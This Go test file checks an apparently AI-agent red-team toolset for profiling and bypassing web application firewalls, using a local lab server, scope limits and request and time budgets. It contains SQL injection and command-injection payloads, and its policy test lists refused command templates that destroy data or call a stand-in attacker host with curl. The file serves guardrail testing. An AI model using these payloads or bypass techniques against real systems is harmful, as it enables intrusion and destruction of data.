package agent

import (
	"context"
	"encoding/json"
	"errors"
	"fmt"
	"net/http"
	"net/http/httptest"
	"strconv"
	"strings"
	"sync"
	"testing"
	"time"

	"github.com/Autumn-27/artex/db"
	"github.com/Autumn-27/artex/traffic"
	actool "github.com/Autumn-27/norma/tool"
)

// redteamMemoryRecorder is the task evidence store the red-team tools need: a
// recorder that can also read the exchanges back.
type redteamMemoryRecorder struct {
	mu       sync.Mutex
	seq      int
	answers  map[string]traffic.AccessExchange
	recorded []traffic.WireExchange
}

func newRedteamMemoryRecorder() *redteamMemoryRecorder {
	return &redteamMemoryRecorder{answers: map[string]traffic.AccessExchange{}}
}

func (r *redteamMemoryRecorder) seed(id, method, rawURL string, reqHeaders []traffic.HARHeader, reqBody []byte,
	status int, respHeaders []traffic.HARHeader, respBody string) {
	r.mu.Lock()
	defer r.mu.Unlock()
	r.answers[id] = traffic.AccessExchange{
		ID: id, Method: method, URL: rawURL, Headers: reqHeaders, Body: reqBody,
		Answer: traffic.NewAccessAnswer(status, respHeaders, []byte(respBody), true),
	}
}

func (r *redteamMemoryRecorder) RecordWireExchange(e traffic.WireExchange) (string, error) {
	r.mu.Lock()
	defer r.mu.Unlock()
	r.seq++
	id := fmt.Sprintf("1700000000-%04d", r.seq)
	r.recorded = append(r.recorded, e)
	r.answers[id] = traffic.AccessExchange{
		ID: id, Method: e.Method, URL: e.URL,
		Headers: headHeaders(e.RequestHead), Body: append([]byte(nil), e.RequestBody...),
		Answer: traffic.NewAccessAnswer(headStatus(e.ResponseHead), headHeaders(e.ResponseHead),
			append([]byte(nil), e.ResponseBody...), !e.Incomplete),
	}
	return id, nil
}

func (r *redteamMemoryRecorder) AccessExchange(_ context.Context, _ int64, id string) (traffic.AccessExchange, error) {
	r.mu.Lock()
	defer r.mu.Unlock()
	x, ok := r.answers[id]
	if !ok {
		return traffic.AccessExchange{}, errors.New("not an exchange of this task")
	}
	return x, nil
}

func (r *redteamMemoryRecorder) count() int {
	r.mu.Lock()
	defer r.mu.Unlock()
	return len(r.recorded)
}

func headHeaders(head []byte) []traffic.HARHeader {
	text := strings.ReplaceAll(string(head), "\r\n", "\n")
	lines := strings.Split(text, "\n")
	out := make([]traffic.HARHeader, 0, len(lines))
	for i, line := range lines {
		if i == 0 || line == "" {
			continue
		}
		name, value, ok := strings.Cut(line, ":")
		if !ok {
			continue
		}
		out = append(out, traffic.HARHeader{Name: strings.TrimSpace(name), Value: strings.TrimSpace(value)})
	}
	return out
}

func headStatus(head []byte) int {
	line := string(head)
	if i := strings.IndexAny(line, "\r\n"); i >= 0 {
		line = line[:i]
	}
	fields := strings.Fields(line)
	if len(fields) < 2 {
		return 0
	}
	status, err := strconv.Atoi(fields[1])
	if err != nil {
		return 0
	}
	return status
}

// redteamTaskID is the task attribution of a test store. It is derived from the
// exploration so two tests never share a task_id: sessions are keyed by it and a
// shared value would leak active sessions from one test into another.
func redteamTaskID(store *db.ExplorationStore) string { return strconv.FormatInt(store.ID(), 10) }

// redteamCtx builds a scoped worker run with the red-team runtime attached.
func redteamCtx(rec *redteamMemoryRecorder, on bool, store *db.ExplorationStore) context.Context {
	ctx := wireTestContext(redteamTaskID(store), []string{"127.0.0.1/32"}, nil)
	ctx = WithRunInfo(ctx, RunInfo{TaskID: 7, ExplorationID: store.ID(), IntentID: 11})
	// A typed-nil recorder would be a non-nil interface, which is exactly what the
	// gate (correctly) treats as "configured". Pass a real nil interface instead.
	var runtime WireRecorder
	if rec != nil {
		runtime = rec
	}
	return WithRedteamRuntime(ctx, fakeRedteamRuntime{on: on, rec: runtime})
}

func callTool(t *testing.T, tool actool.CoreTool, ctx context.Context, input map[string]any) actool.Result {
	t.Helper()
	raw, err := json.Marshal(input)
	if err != nil {
		t.Fatal(err)
	}
	res, err := tool.Call(ctx, raw, &actool.ToolContext{})
	if err != nil {
		t.Fatalf("%s: %v", tool.Name(), err)
	}
	return res
}

// --- waf_profile ---

func TestWAFProfileRecordsStatus403(t *testing.T) {
	store := guardTaskStore(t)
	rec := newRedteamMemoryRecorder()
	rec.seed("benign", "GET", "http://127.0.0.1:9999/search?q=hello", nil, nil, 200, nil, "search results for hello")
	rec.seed("blocked", "GET", "http://127.0.0.1:9999/search?q=1+UNION+SELECT", nil, nil, 403,
		[]traffic.HARHeader{{Name: "Content-Type", Value: "text/html"}}, "Request blocked by the web application firewall")

	tsx := NewToolSet(store, "worker")
	res := callTool(t, tsx.wafProfileTool(), redteamCtx(rec, true, store), map[string]any{
		"blocked_exchange_id": "blocked",
		"benign_exchange_id":  "benign",
	})
	if res.IsError {
		t.Fatalf("waf_profile failed: %s", res.Flatten())
	}
	var out struct {
		ProfileID   int64    `json:"profile_id"`
		BlockKind   string   `json:"block_kind"`
		BlockStatus int      `json:"block_status"`
		EvidenceIDs []string `json:"evidence_ids"`
		Worth       bool     `json:"worth_bypassing"`
		Fragment    string   `json:"fragment"`
	}
	if err := json.Unmarshal([]byte(res.Flatten()), &out); err != nil {
		t.Fatalf("output: %v %q", err, res.Flatten())
	}
	if out.BlockKind != "status_403" || out.BlockStatus != 403 || out.ProfileID == 0 || !out.Worth {
		t.Fatalf("profile = %+v", out)
	}
	if len(out.EvidenceIDs) != 2 {
		t.Fatalf("evidence ids = %v", out.EvidenceIDs)
	}
	if strings.Contains(strings.ToLower(out.Fragment), "cookie") {
		t.Fatalf("the fragment kept a credential header: %q", out.Fragment)
	}
	facts, err := store.FactsBySubtype("waf_profile")
	if err != nil || len(facts) != 1 {
		t.Fatalf("profile facts = %d, %v", len(facts), err)
	}
	// The tool is the only writer: record_fact must not accept the subtype.
	if _, _, err := decodeRecordFactInput([]byte(`{"facts":[{"summary":"x","subtype":"waf_profile"}]}`)); err == nil {
		t.Fatal("record_fact accepted a tool-owned subtype")
	}
}

func TestWAFProfileRefusesWithoutSwitchAndWithoutRecorder(t *testing.T) {
	store := guardTaskStore(t)
	rec := newRedteamMemoryRecorder()
	rec.seed("blocked", "GET", "http://127.0.0.1:9999/x", nil, nil, 403, nil, "Forbidden")
	in := map[string]any{"blocked_exchange_id": "blocked"}

	off := callTool(t, NewToolSet(store, "worker").wafProfileTool(), redteamCtx(rec, false, store), in)
	if !off.IsError || !strings.Contains(off.Flatten(), "switch is off") {
		t.Fatalf("switch off: %v %q", off.IsError, off.Flatten())
	}
	noRec := callTool(t, NewToolSet(store, "worker").wafProfileTool(), redteamCtx(nil, true, store), in)
	if !noRec.IsError || !strings.Contains(noRec.Flatten(), "evidence storage is unavailable") {
		t.Fatalf("no recorder: %v %q", noRec.IsError, noRec.Flatten())
	}
	if rec.count() != 0 {
		t.Fatalf("%d requests were sent by a refused call", rec.count())
	}
	if facts, _ := store.FactsBySubtype("waf_profile"); len(facts) != 0 {
		t.Fatalf("%d facts were written by a refused call", len(facts))
	}
}

// --- waf_bypass ---

// wafLabServer is the smallest faithful model of the two layers a WAF bypass
// has to cross: a filter that matches the plain keyword and an application that
// shows a database error on an unbalanced quote.
type wafLabServer struct {
	*httptest.Server
	mu       sync.Mutex
	requests int
	keyword  string
	// delay makes every answer slow, so a test can prove the wall-clock budget.
	delay time.Duration
}

func newWAFLabServer(t *testing.T, keyword string) *wafLabServer {
	t.Helper()
	s := &wafLabServer{keyword: keyword}
	s.Server = httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		s.mu.Lock()
		s.requests++
		delay := s.delay
		s.mu.Unlock()
		if delay > 0 {
			time.Sleep(delay)
		}
		q := r.URL.Query().Get("q")
		if s.keyword != "" && strings.Contains(q, s.keyword) {
			w.WriteHeader(403)
			_, _ = w.Write([]byte("Request blocked by the web application firewall"))
			return
		}
		if strings.Count(q, "'")%2 == 1 {
			w.WriteHeader(500)
			_, _ = w.Write([]byte("SQLSTATE[42000]: Syntax error or access violation"))
			return
		}
		_, _ = w.Write([]byte("ok"))
	}))
	t.Cleanup(s.Close)
	return s
}

func (s *wafLabServer) count() int {
	s.mu.Lock()
	defer s.mu.Unlock()
	return s.requests
}

func TestWAFBypassConfirmsSQLiOnlyThroughTheSemanticOracle(t *testing.T) {
	srv := newWAFLabServer(t, "UNION SELECT")
	store := guardTaskStore(t)
	rec := newRedteamMemoryRecorder()
	rec.seed("benign", "GET", srv.URL+"/search?q=hello", nil, nil, 200, nil, "ok")
	rec.seed("blocked", "GET", srv.URL+"/search?q=1%20UNION%20SELECT", nil, nil, 403, nil,
		"Request blocked by the web application firewall")

	tsx := NewToolSet(store, "worker")
	ctx := redteamCtx(rec, true, store)
	res := callTool(t, tsx.wafBypassTool(), ctx, map[string]any{
		"blocked_exchange_id": "blocked",
		"benign_exchange_id":  "benign",
		"mode":                "payload",
		"tampers":             []string{"sqli_comment_split"},
		"verify": map[string]any{
			"type": "sqli_boolean", "param": "q", "in": "query",
		},
	})
	if res.IsError {
		t.Fatalf("waf_bypass failed: %s", res.Flatten())
	}
	var out struct {
		RequestsSent     int  `json:"requests_sent"`
		SemanticVerified bool `json:"semantic_verified"`
		Candidates       []struct {
			Tamper           string `json:"tamper"`
			SemanticVerified bool   `json:"semantic_verified"`
			Verify           struct {
				Verdict string `json:"verdict"`
			} `json:"verify"`
		} `json:"candidates"`
	}
	if err := json.Unmarshal([]byte(res.Flatten()), &out); err != nil {
		t.Fatalf("output: %v %q", err, res.Flatten())
	}
	if !out.SemanticVerified {
		t.Fatalf("no semantic verdict: %s", res.Flatten())
	}
	if out.RequestsSent == 0 || out.RequestsSent > wafBypassMaxRequests {
		t.Fatalf("requests sent = %d", out.RequestsSent)
	}
	if len(out.Candidates) == 0 || out.Candidates[0].Tamper != "sqli_comment_split" ||
		!out.Candidates[0].SemanticVerified || out.Candidates[0].Verify.Verdict != "confirmed" {
		t.Fatalf("candidates = %+v", out.Candidates)
	}
	if srv.count() > wafBypassMaxRequests {
		t.Fatalf("the lab saw %d requests, budget is %d", srv.count(), wafBypassMaxRequests)
	}
	// The confirmed bypass is recorded as a new profile fact.
	facts, err := store.FactsBySubtype("waf_profile")
	if err != nil || len(facts) == 0 {
		t.Fatalf("bypass fact = %d, %v", len(facts), err)
	}
}

func TestWAFBypassReportsUnverifiedCandidateWithoutOracleProof(t *testing.T) {
	// A filter that lets everything through but an application that never breaks:
	// the transform "passes" the WAF and still proves nothing.
	srv := newWAFLabServer(t, "")
	store := guardTaskStore(t)
	rec := newRedteamMemoryRecorder()
	rec.seed("blocked", "GET", srv.URL+"/search?q=hello", nil, nil, 403, nil, "Forbidden")

	tsx := NewToolSet(store, "worker")
	res := callTool(t, tsx.wafBypassTool(), redteamCtx(rec, true, store), map[string]any{
		"blocked_exchange_id": "blocked",
		"mode":                "payload",
		"tampers":             []string{"sqli_comment_split"},
		"verify":              map[string]any{"type": "sqli_boolean", "param": "q", "in": "query"},
	})
	if res.IsError {
		t.Fatalf("waf_bypass failed: %s", res.Flatten())
	}
	var out struct {
		SemanticVerified     bool `json:"semantic_verified"`
		UnverifiedCandidates int  `json:"unverified_candidates"`
	}
	if err := json.Unmarshal([]byte(res.Flatten()), &out); err != nil {
		t.Fatalf("output: %v %q", err, res.Flatten())
	}
	if out.SemanticVerified {
		t.Fatalf("a non-injectable backend must not be confirmed: %s", res.Flatten())
	}
	if facts, _ := store.FactsBySubtype("waf_profile"); len(facts) != 0 {
		t.Fatalf("a bypass fact was written without a confirmed verdict")
	}
}

func TestWAFBypassStopsWhenTheBlockNoLongerReproduces(t *testing.T) {
	// The recorded exponent says 403 but the target now answers 200: nothing can
	// be claimed.
	srv := newWAFLabServer(t, "")
	store := guardTaskStore(t)
	rec := newRedteamMemoryRecorder()
	rec.seed("blocked", "GET", srv.URL+"/search?q=hello", nil, nil, 403, nil, "Forbidden")

	res := callTool(t, NewToolSet(store, "worker").wafBypassTool(), redteamCtx(rec, true, store), map[string]any{
		"blocked_exchange_id": "blocked",
		"mode":                "protocol",
	})
	var out struct {
		Stopped      string `json:"stopped"`
		RequestsSent int    `json:"requests_sent"`
	}
	if err := json.Unmarshal([]byte(res.Flatten()), &out); err != nil {
		t.Fatalf("output: %v %q", err, res.Flatten())
	}
	if out.Stopped != "block_no_longer_reproducible" || out.RequestsSent != 1 {
		t.Fatalf("outcome = %+v (%s)", out, res.Flatten())
	}
}

func TestWAFBypassRequiresAnOracleForPayloadMode(t *testing.T) {
	store := guardTaskStore(t)
	rec := newRedteamMemoryRecorder()
	rec.seed("blocked", "GET", "http://127.0.0.1:1/x?q=1", nil, nil, 403, nil, "Forbidden")
	res := callTool(t, NewToolSet(store, "worker").wafBypassTool(), redteamCtx(rec, true, store), map[string]any{
		"blocked_exchange_id": "blocked",
		"mode":                "payload",
	})
	if !res.IsError || !strings.Contains(res.Flatten(), "needs verify") {
		t.Fatalf("payload without verify: %v %q", res.IsError, res.Flatten())
	}
	if rec.count() != 0 {
		t.Fatalf("%d requests sent by a refused call", rec.count())
	}
}

func TestWAFBypassRefusesOutOfScopeTarget(t *testing.T) {
	store := guardTaskStore(t)
	rec := newRedteamMemoryRecorder()
	rec.seed("blocked", "GET", "http://10.99.99.99:8080/search?q=1", nil, nil, 403, nil, "Forbidden")
	res := callTool(t, NewToolSet(store, "worker").wafBypassTool(), redteamCtx(rec, true, store), map[string]any{
		"blocked_exchange_id": "blocked",
		"mode":                "protocol",
	})
	if !res.IsError || !strings.Contains(res.Flatten(), "blocked") {
		t.Fatalf("out of scope: %v %q", res.IsError, res.Flatten())
	}
	if rec.count() != 0 {
		t.Fatalf("%d requests were sent out of scope", rec.count())
	}
}

// B2: the request budget is enforced before every send, so no oracle can
// overrun it. max_requests=1 leaves only the calibration; max_requests=2 lets the
// oracle start and then cuts it off mid-way.
func TestWAFBypassNeverExceedsTheRequestBudget(t *testing.T) {
	for _, tc := range []struct {
		name   string
		verify map[string]any
		tamper string
	}{
		{"sqli_boolean", map[string]any{"type": "sqli_boolean", "param": "q", "in": "query"}, "sqli_comment_split"},
		{"sqli_timing", map[string]any{"type": "sqli_timing", "param": "q", "in": "query", "template": "1' AND SLEEP({delay})-- -"}, "sqli_comment_split"},
		{"cmd_marker", map[string]any{"type": "cmd_marker", "param": "q", "in": "query", "template": "127.0.0.1; {{CMD}}"}, "cmd_ifs"},
	} {
		for _, budget := range []int{1, 2} {
			srv := newWAFLabServer(t, "UNION SELECT")
			store := guardTaskStore(t)
			rec := newRedteamMemoryRecorder()
			rec.seed("benign", "GET", srv.URL+"/search?q=hello", nil, nil, 200, nil, "ok")
			rec.seed("blocked", "GET", srv.URL+"/search?q=1%20UNION%20SELECT", nil, nil, 403, nil,
				"Request blocked by the web application firewall")

			res := callTool(t, NewToolSet(store, "worker").wafBypassTool(), redteamCtx(rec, true, store), map[string]any{
				"blocked_exchange_id": "blocked",
				"benign_exchange_id":  "benign",
				"mode":                "payload",
				"tampers":             []string{tc.tamper},
				"verify":              tc.verify,
				"max_requests":        budget,
			})
			if res.IsError {
				t.Fatalf("%s/%d: %s", tc.name, budget, res.Flatten())
			}
			var out struct {
				RequestsSent     int    `json:"requests_sent"`
				Stopped          string `json:"stopped"`
				SemanticVerified bool   `json:"semantic_verified"`
			}
			if err := json.Unmarshal([]byte(res.Flatten()), &out); err != nil {
				t.Fatalf("%s/%d output: %v %q", tc.name, budget, err, res.Flatten())
			}
			if out.RequestsSent > budget {
				t.Fatalf("%s/%d: requests_sent = %d, budget %d", tc.name, budget, out.RequestsSent, budget)
			}
			if srv.count() > budget {
				t.Fatalf("%s/%d: the target saw %d requests, budget %d", tc.name, budget, srv.count(), budget)
			}
			if out.Stopped != "budget" {
				t.Fatalf("%s/%d: stopped = %q, want budget", tc.name, budget, out.Stopped)
			}
			if out.SemanticVerified {
				t.Fatalf("%s/%d: a budget-cut run must not claim a verdict", tc.name, budget)
			}
		}
	}
}

// B4: a cmd_marker template is a command, so its fixed part must pass the policy.
func TestWAFBypassCmdMarkerTemplatePolicy(t *testing.T) {
	srv := newWAFLabServer(t, "UNION SELECT")
	store := guardTaskStore(t)
	rec := newRedteamMemoryRecorder()
	rec.seed("blocked", "GET", srv.URL+"/search?q=1%20UNION%20SELECT", nil, nil, 403, nil, "Forbidden")

	for _, template := range []string{
		"id; rm -rf / # {{CMD}}",
		"crontab -l; {{CMD}}",
		"curl http://evil.example.com/x; {{CMD}}",
		"{{CMD}} {{CMD}}",
	} {
		before := srv.count()
		res := callTool(t, NewToolSet(store, "worker").wafBypassTool(), redteamCtx(rec, true, store), map[string]any{
			"blocked_exchange_id": "blocked",
			"mode":                "payload",
			"tampers":             []string{"cmd_ifs"},
			"verify": map[string]any{
				"type": "cmd_marker", "param": "q", "in": "query", "template": template,
			},
		})
		if !res.IsError || !strings.Contains(res.Flatten(), "refused by policy") {
			t.Fatalf("%q: %v %q", template, res.IsError, res.Flatten())
		}
		if srv.count() != before {
			t.Fatalf("%q: %d requests were sent", template, srv.count()-before)
		}
	}
}

// AC-WAF-05: a profile that shows no refusal is not a bypass target, and no
// variant is sent.
func TestWAFBypassSendsNothingWithoutARealBlock(t *testing.T) {
	srv := newWAFLabServer(t, "")
	store := guardTaskStore(t)
	rec := newRedteamMemoryRecorder()
	rec.seed("benign", "GET", srv.URL+"/search?q=hello", nil, nil, 200, nil, "ok")
	rec.seed("same", "GET", srv.URL+"/search?q=hi", nil, nil, 200, nil, "ok")

	res := callTool(t, NewToolSet(store, "worker").wafBypassTool(), redteamCtx(rec, true, store), map[string]any{
		"blocked_exchange_id": "same",
		"benign_exchange_id":  "benign",
		"mode":                "protocol",
	})
	if res.IsError {
		t.Fatalf("waf_bypass failed: %s", res.Flatten())
	}
	var out struct {
		Stopped      string           `json:"stopped"`
		RequestsSent int              `json:"requests_sent"`
		Candidates   []map[string]any `json:"candidates"`
	}
	if err := json.Unmarshal([]byte(res.Flatten()), &out); err != nil {
		t.Fatalf("output: %v %q", err, res.Flatten())
	}
	if out.Stopped != "no_block_observed" || out.RequestsSent != 0 || len(out.Candidates) != 0 {
		t.Fatalf("outcome = %+v (%s)", out, res.Flatten())
	}
	if srv.count() != 0 {
		t.Fatalf("the target saw %d requests", srv.count())
	}
}

// AC-WAF-12: a profile past its TTL is refused and marked expired by the list.
func TestWAFProfileTTLIsEnforced(t *testing.T) {
	srv := newWAFLabServer(t, "UNION SELECT")
	store := guardTaskStore(t)
	rec := newRedteamMemoryRecorder()
	rec.seed("blocked", "GET", srv.URL+"/search?q=1%20UNION%20SELECT", nil, nil, 403, nil, "Forbidden")

	past := time.Now().Add(-time.Hour).UTC().Format(time.RFC3339)
	stale := addGuardNode(t, store, db.KindFact, map[string]any{
		"subtype": "waf_profile", "host": "127.0.0.1", "route_key": "GET /search",
		"block_kind": "status_403", "block_status": 403, "confidence": "observed",
		"observed_at": past, "expires_at": past,
		"seed_exchange_id": "blocked", "evidence_ids": []string{"blocked"},
	}, "confirmed")

	res := callTool(t, NewToolSet(store, "worker").wafBypassTool(), redteamCtx(rec, true, store), map[string]any{
		"profile_id": stale,
		"mode":       "protocol",
	})
	if !res.IsError || !strings.Contains(res.Flatten(), "expired") {
		t.Fatalf("expired profile: %v %q", res.IsError, res.Flatten())
	}
	if srv.count() != 0 {
		t.Fatalf("an expired profile sent %d requests", srv.count())
	}

	listed := callTool(t, NewToolSet(store, "worker").wafProfileListTool(), redteamCtx(rec, true, store), map[string]any{})
	if listed.IsError {
		t.Fatalf("waf_profile_list failed: %s", listed.Flatten())
	}
	var list struct {
		Profiles []struct {
			ID      int64 `json:"id"`
			Expired bool  `json:"expired"`
		} `json:"profiles"`
	}
	if err := json.Unmarshal([]byte(listed.Flatten()), &list); err != nil {
		t.Fatalf("list output: %v %q", err, listed.Flatten())
	}
	found := false
	for _, p := range list.Profiles {
		if p.ID == stale {
			found = true
			if !p.Expired {
				t.Fatal("an expired profile is not marked")
			}
		}
	}
	if !found {
		t.Fatalf("the profile is not listed: %+v", list.Profiles)
	}
}

// M3: a confirmed bypass returns the id of the fact it wrote, and passing that id
// back retries the confirmed transform first, so the second run spends fewer
// requests.
func TestWAFBypassReusesTheConfirmedTransform(t *testing.T) {
	srv := newWAFLabServer(t, "UNION SELECT")
	store := guardTaskStore(t)
	rec := newRedteamMemoryRecorder()
	rec.seed("benign", "GET", srv.URL+"/search?q=hello", nil, nil, 200, nil, "ok")
	rec.seed("blocked", "GET", srv.URL+"/search?q=1%20UNION%20SELECT", nil, nil, 403, nil,
		"Request blocked by the web application firewall")
	tsx := NewToolSet(store, "worker")
	ctx := redteamCtx(rec, true, store)

	type bypassOutcome struct {
		ProfileID        int64 `json:"profile_id"`
		RequestsSent     int   `json:"requests_sent"`
		SemanticVerified bool  `json:"semantic_verified"`
		Candidates       []struct {
			Tamper           string `json:"tamper"`
			SemanticVerified bool   `json:"semantic_verified"`
		} `json:"candidates"`
	}
	run := func(input map[string]any) bypassOutcome {
		t.Helper()
		res := callTool(t, tsx.wafBypassTool(), ctx, input)
		if res.IsError {
			t.Fatalf("waf_bypass: %s", res.Flatten())
		}
		var out bypassOutcome
		if err := json.Unmarshal([]byte(res.Flatten()), &out); err != nil {
			t.Fatalf("output: %v %q", err, res.Flatten())
		}
		return out
	}

	first := run(map[string]any{
		"blocked_exchange_id": "blocked",
		"benign_exchange_id":  "benign",
		"mode":                "payload",
		// The first tamper does not get through; the second one confirms.
		"tampers": []string{"sqli_keyword_case", "sqli_comment_split"},
		"verify":  map[string]any{"type": "sqli_boolean", "param": "q", "in": "query"},
	})
	if !first.SemanticVerified || first.ProfileID == 0 {
		t.Fatalf("first run = %+v", first)
	}
	confirmed := false
	for _, c := range first.Candidates {
		if c.Tamper == "sqli_comment_split" && c.SemanticVerified {
			confirmed = true
		}
	}
	if !confirmed {
		t.Fatalf("the confirmed transform was not recorded: %+v", first.Candidates)
	}

	second := run(map[string]any{
		"profile_id": first.ProfileID,
		"mode":       "payload",
		"verify":     map[string]any{"type": "sqli_boolean", "param": "q", "in": "query"},
	})
	if !second.SemanticVerified {
		t.Fatalf("the second run did not confirm: %+v", second)
	}
	if len(second.Candidates) == 0 || second.Candidates[0].Tamper != "sqli_comment_split" {
		t.Fatalf("the confirmed transform was not tried first: %+v", second.Candidates)
	}
	if second.RequestsSent >= first.RequestsSent {
		t.Fatalf("reuse did not save requests: first %d, second %d", first.RequestsSent, second.RequestsSent)
	}
}

// R4-M1: a call is bounded in wall-clock time, not only in request count. Every
// per-request timeout is 15s, so 24 variants alone would allow six minutes.
func TestWAFBypassRespectsTheTimeBudget(t *testing.T) {
	srv := newWAFLabServer(t, "UNION SELECT")
	srv.delay = 150 * time.Millisecond
	store := guardTaskStore(t)
	rec := newRedteamMemoryRecorder()
	rec.seed("benign", "GET", srv.URL+"/search?q=hello", nil, nil, 200, nil, "ok")
	rec.seed("blocked", "GET", srv.URL+"/search?q=1%20UNION%20SELECT", nil, nil, 403, nil,
		"Request blocked by the web application firewall")

	before := wafBypassTimeout
	wafBypassTimeout = 200 * time.Millisecond
	t.Cleanup(func() { wafBypassTimeout = before })

	start := time.Now()
	// Several tampers, so the loop re-checks the deadline after the first one and
	// the stop reason is deterministic; the bound on the elapsed time is what the
	// budget really promises.
	res := callTool(t, NewToolSet(store, "worker").wafBypassTool(), redteamCtx(rec, true, store), map[string]any{
		"blocked_exchange_id": "blocked",
		"benign_exchange_id":  "benign",
		"mode":                "payload",
		"tampers":             []string{"sqli_comment_split", "sqli_keyword_case", "sqli_space_tab"},
		"verify":              map[string]any{"type": "sqli_boolean", "param": "q", "in": "query"},
	})
	elapsed := time.Since(start)
	if res.IsError {
		t.Fatalf("waf_bypass: %s", res.Flatten())
	}
	var out struct {
		Stopped          string `json:"stopped"`
		RequestsSent     int    `json:"requests_sent"`
		SemanticVerified bool   `json:"semantic_verified"`
	}
	if err := json.Unmarshal([]byte(res.Flatten()), &out); err != nil {
		t.Fatalf("output: %v %q", err, res.Flatten())
	}
	// The promise is a bound on the wall clock, not an exact cut-off instant. A
	// request already on the wire may finish after the deadline (the per-request
	// timeout is 15s), so the slack covers at most one in-flight answer.
	if elapsed > wafBypassTimeout+2*time.Second {
		t.Fatalf("the call took %v, the budget was %v", elapsed, wafBypassTimeout)
	}
	if elapsed < wafBypassTimeout/2 {
		t.Fatalf("the call finished in %v, so it never reached the budget", elapsed)
	}
	if out.SemanticVerified {
		t.Fatalf("a budget-cut run claimed a verdict: %+v", out)
	}
	if out.Stopped != "timeout" {
		t.Fatalf("stopped = %q, want timeout", out.Stopped)
	}
	if out.RequestsSent >= wafBypassMaxRequests {
		t.Fatalf("requests_sent = %d: the deadline did not cut the run", out.RequestsSent)
	}
}

// N5: a transform that crosses the WAF but proves nothing is counted as an
// unverified candidate, never as a verdict.
func TestWAFBypassCountsUnverifiedCandidates(t *testing.T) {
	srv := newWAFLabServer(t, "UNION SELECT")
	store := guardTaskStore(t)
	rec := newRedteamMemoryRecorder()
	rec.seed("benign", "GET", srv.URL+"/search?q=hello", nil, nil, 200, nil, "ok")
	rec.seed("blocked", "GET", srv.URL+"/search?q=1%20UNION%20SELECT", nil, nil, 403, nil,
		"Request blocked by the web application firewall")

	res := callTool(t, NewToolSet(store, "worker").wafBypassTool(), redteamCtx(rec, true, store), map[string]any{
		"blocked_exchange_id": "blocked",
		"benign_exchange_id":  "benign",
		"mode":                "payload",
		"tampers":             []string{"sqli_comment_split"},
		// The marker cannot run on this endpoint, so the transform is only a candidate.
		"verify": map[string]any{
			"type": "cmd_marker", "param": "q", "in": "query", "template": "127.0.0.1; {{CMD}}",
		},
	})
	if res.IsError {
		t.Fatalf("waf_bypass: %s", res.Flatten())
	}
	var out struct {
		SemanticVerified     bool `json:"semantic_verified"`
		UnverifiedCandidates int  `json:"unverified_candidates"`
		Candidates           []struct {
			MatchesBlocked bool   `json:"matches_blocked"`
			Error          string `json:"error"`
		} `json:"candidates"`
	}
	if err := json.Unmarshal([]byte(res.Flatten()), &out); err != nil {
		t.Fatalf("output: %v %q", err, res.Flatten())
	}
	if out.SemanticVerified {
		t.Fatalf("a non-executing marker must not confirm: %s", res.Flatten())
	}
	if out.UnverifiedCandidates == 0 {
		t.Fatalf("the crossing transform was not counted as an unverified candidate: %s", res.Flatten())
	}
	if facts, _ := store.FactsBySubtype("waf_profile"); len(facts) != 0 {
		t.Fatalf("an unverified run wrote %d profile facts", len(facts))
	}
}
